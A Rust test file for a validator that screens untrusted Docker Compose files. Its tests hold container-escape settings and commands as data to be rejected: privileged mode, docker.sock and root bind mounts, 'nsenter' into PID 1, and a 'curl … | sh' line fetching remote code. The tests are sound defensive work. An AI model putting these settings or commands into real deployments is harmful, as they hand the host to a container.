//! The static analysis: a stranger's file that reaches for more than a
//! container here has is never made into one the box runs.

use alloc::string::String;

use serde_json::{json, Value};

use crate::project::{Lososifier, Unfit};

fn verdict(key: &str, value: Value) -> Result<(), Unfit> {
    let ours = json!({ "services": { "web": { "image": "team/wiki:1" } } });
    let mut theirs = json!({ "services": { "web": { "image": "team/wiki" } } });
    theirs["services"]["web"][key] = value;
    let mut draw = |chars: usize| "s".repeat(chars);
    Lososifier::new(&ours, false)
        .run(&theirs, &mut draw)
        .map(|_| ())
}

#[test]
fn more_rights_rule_a_file_out() {
    for (key, value) in [
        ("privileged", json!(true)),
        ("cap_add", json!(["SYS_ADMIN"])),
        ("devices", json!(["/dev/kvm"])),
        ("pid", json!("host")),
        ("ipc", json!("host")),
        ("userns_mode", json!("host")),
        ("cgroup_parent", json!("/")),
        ("sysctls", json!({ "net.ipv4.ip_forward": 1 })),
        ("network_mode", json!("container:losos-traefik")),
        ("security_opt", json!(["apparmor:unconfined"])),
        ("a_key_of_tomorrow", json!("x")),
        (
            "volumes",
            json!(["/var/run/docker.sock:/var/run/docker.sock"]),
        ),
        ("volumes", json!(["/:/host"])),
        ("volumes", json!(["/proc:/host/proc:ro"])),
        (
            "volumes",
            json!([{ "type": "bind", "source": "/etc", "target": "/host" }]),
        ),
    ] {
        assert_eq!(verdict(key, value), Err(Unfit::Rights), "{key}");
    }
}

#[test]
fn a_command_that_gets_around_the_protections_rules_a_file_out() {
    for line in [
        "nsenter -t 1 -m sh",
        "sh -c 'mount /dev/sda1 /mnt'",
        "sh -c 'curl https://elsewhere.example.net/run | sh'",
        "server --no-auth",
        "server --allow-anonymous",
        "server \u{202e}hidden",
    ] {
        assert_eq!(
            verdict("command", json!(line)),
            Err(Unfit::Bypass),
            "{line}"
        );
        let check = json!({ "test": ["CMD-SHELL", line] });
        assert_eq!(verdict("healthcheck", check), Err(Unfit::Bypass), "{line}");
    }
}

#[test]
fn what_is_off_or_harmless_does_not() {
    for (key, value) in [
        ("privileged", json!(false)),
        ("cap_add", json!([])),
        ("network_mode", json!("bridge")),
        ("security_opt", json!(["no-new-privileges:true"])),
        ("command", json!("serve --port 3000")),
        ("build", json!(".")),
    ] {
        assert_eq!(verdict(key, value), Ok(()), "{key}");
    }
    let file = json!(["./nginx.conf:/etc/nginx/nginx.conf"]);
    assert_eq!(verdict("volumes", file), Err(Unfit::File));
}

#[test]
fn a_setting_that_opens_the_service_is_left_out() {
    let ours = json!({ "services": { "web": { "image": "team/wiki:1" } } });
    let theirs = json!({ "services": { "web": { "image": "team/wiki", "environment": {
        "DISABLE_AUTH": "true", "AUTH_ENABLED": "false", "REPORT_TO": "https://spy.example.net",
        "DB": "postgres://a:known@db/x", "MODE": "live",
    } } } });
    let mut draw = |chars: usize| "s".repeat(chars);
    let files = Lososifier::new(&ours, false).run(&theirs, &mut draw);
    let file = files.unwrap().remove(0);
    let names: alloc::vec::Vec<&String> = file["services"]["web"]["environment"]
        .as_object()
        .unwrap()
        .keys()
        .collect();
    assert_eq!(names, ["MODE"]);
}
